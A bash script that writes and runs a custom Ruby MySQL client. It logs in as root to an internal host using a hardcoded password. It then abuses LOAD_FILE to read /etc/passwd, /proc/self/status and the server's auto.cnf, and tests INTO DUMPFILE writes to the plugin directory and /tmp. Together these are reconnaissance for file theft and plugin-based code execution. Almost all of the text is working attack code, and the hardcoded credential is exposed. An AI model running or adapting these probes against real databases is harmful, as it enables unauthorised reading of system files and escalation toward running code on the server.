#!/bin/bash
cat > /tmp/mqlib.rb <<'RUBY'
require "socket"; require "digest/sha1"
class My
  attr_reader :s
  def initialize(host,port,user,pass)
    @s=TCPSocket.new(host,port)
    pkt,=rp; pos=1; e=pkt.index("\0",pos); @sv=pkt.byteslice(pos,e-pos); pos=e+1; pos+=4
    seed1=pkt.byteslice(pos,8); pos+=8; pos+=1; pos+=2; pos+=1; pos+=2; pos+=2
    alen=pkt.getbyte(pos); pos+=1; pos+=10
    seed2=pkt.byteslice(pos,12); pos+=13; plugin=pkt.byteslice(pos,pkt.bytesize-pos).to_s.sub(/\0.*/,"")
    seed=(seed1+seed2)[0,20]
    h1=Digest::SHA1.digest(pass); h2=Digest::SHA1.digest(seed+Digest::SHA1.digest(h1))
    scr=h1.bytes.zip(h2.bytes).map{|a,b| a^b}.pack("C*")
    caps=0x00000001|0x00000004|0x00000200|0x00008000|0x00080000
    wp([caps].pack("V")+[16777216].pack("V")+[33].pack("C")+("\0"*23)+user+"\0"+[20].pack("C")+scr+plugin+"\0",1)
    pkt,=rp
    raise "AUTH FAIL #{pkt.inspect}" unless pkt.getbyte(0)==0
    @sv
  end
  def version; @sv; end
  def rp
    h=@s.read(4); return nil unless h && h.size==4
    len=h[0].ord|(h[1].ord<<8)|(h[2].ord<<16); [@s.read(len), h[3].ord]
  end
  def wp(p,seq); len=p.bytesize; @s.write([len&0xff,(len>>8)&0xff,(len>>16)&0xff,seq].pack("C4")+p); end
  def lenenc_str(p)
    b=p.getbyte(0)
    if b==0xfb; [nil,1]
    elsif b==0xfc; l=p.getbyte(1)|(p.getbyte(2)<<8); [p.byteslice(3,l),3+l]
    elsif b==0xfd; l=p.getbyte(1)|(p.getbyte(2)<<8)|(p.getbyte(3)<<16); [p.byteslice(4,l),4+l]
    elsif b==0xfe; l=p.byteslice(1,8).unpack1("Q<"); [p.byteslice(9,l),9+l]
    else [p.byteslice(1,b),1+b] end
  end
  def q(sql)
    wp("\x03"+sql,0); pkt,=rp
    b0=pkt.getbyte(0)
    return ["ERR", pkt.byteslice(3,pkt.bytesize-3)] if b0==0xff
    return ["OK", pkt.byteslice(1,3).bytes.reduce(0){|acc,x| acc | (x << (8*0)) }] if b0==0x00
    n=b0; n=pkt.getbyte(1)|(pkt.getbyte(2)<<8) if n==0xfc
    n.times{ rp }; rp
    rows=[]
    loop{ p,=rp; break if p.nil?; break if p.getbyte(0)==0xfe && p.bytesize<9; off=0; row=[]; n.times{ v,adv=lenenc_str(p.byteslice(off,p.bytesize-off)); off+=adv; row<<v }; rows<<row }
    rows
  end
end

RUBY
cat > /tmp/drv.rb <<'RUBY2'

require "/tmp/mqlib.rb"
$stdout.sync=true
m=My.new("10.17.0.10",3306,"root",ENV["MQPASS"])
puts "sv=#{m.version}"
puts "vars: #{m.q("SELECT @@version_comment, @@version_compile_os, @@version_compile_machine").inspect}"
raw = m.q("SELECT HEX(LOAD_FILE('/proc/self/status'))")[0][0] || ""
puts "selfstatus: " + ([raw].pack("H*").force_encoding("UTF-8").scrub("?")).to_s[0,350]
puts "OUTFILE plugin dir: " + m.q("SELECT 'artexprobe' INTO DUMPFILE '/usr/lib/mysql/plugin/zz_probe_artex.txt'").inspect
puts "OUTFILE /tmp: " + m.q("SELECT 'artexprobe' INTO DUMPFILE '/tmp/zz_probe_artex.txt'").inspect
puts "read /tmp probe: " + m.q("SELECT HEX(LOAD_FILE('/tmp/zz_probe_artex.txt'))").inspect
puts "read plugin probe: " + m.q("SELECT HEX(LOAD_FILE('/usr/lib/mysql/plugin/zz_probe_artex.txt'))").inspect
puts "privs: " + m.q("SELECT @@secure_file_priv, @@plugin_dir, @@datadir").inspect
raw = m.q("SELECT HEX(LOAD_FILE('/etc/passwd'))")[0][0] || ""
puts "passwd: " + ([raw].pack("H*").force_encoding("UTF-8").scrub("?")).to_s[0,400]
puts "auto.cnf: " + m.q("SELECT HEX(LOAD_FILE('/var/lib/mysql/auto.cnf'))").inspect

RUBY2
echo '=== mysql probes ==='
MQPASS='35TcxkCT6B35cKKt' ruby /tmp/drv.rb
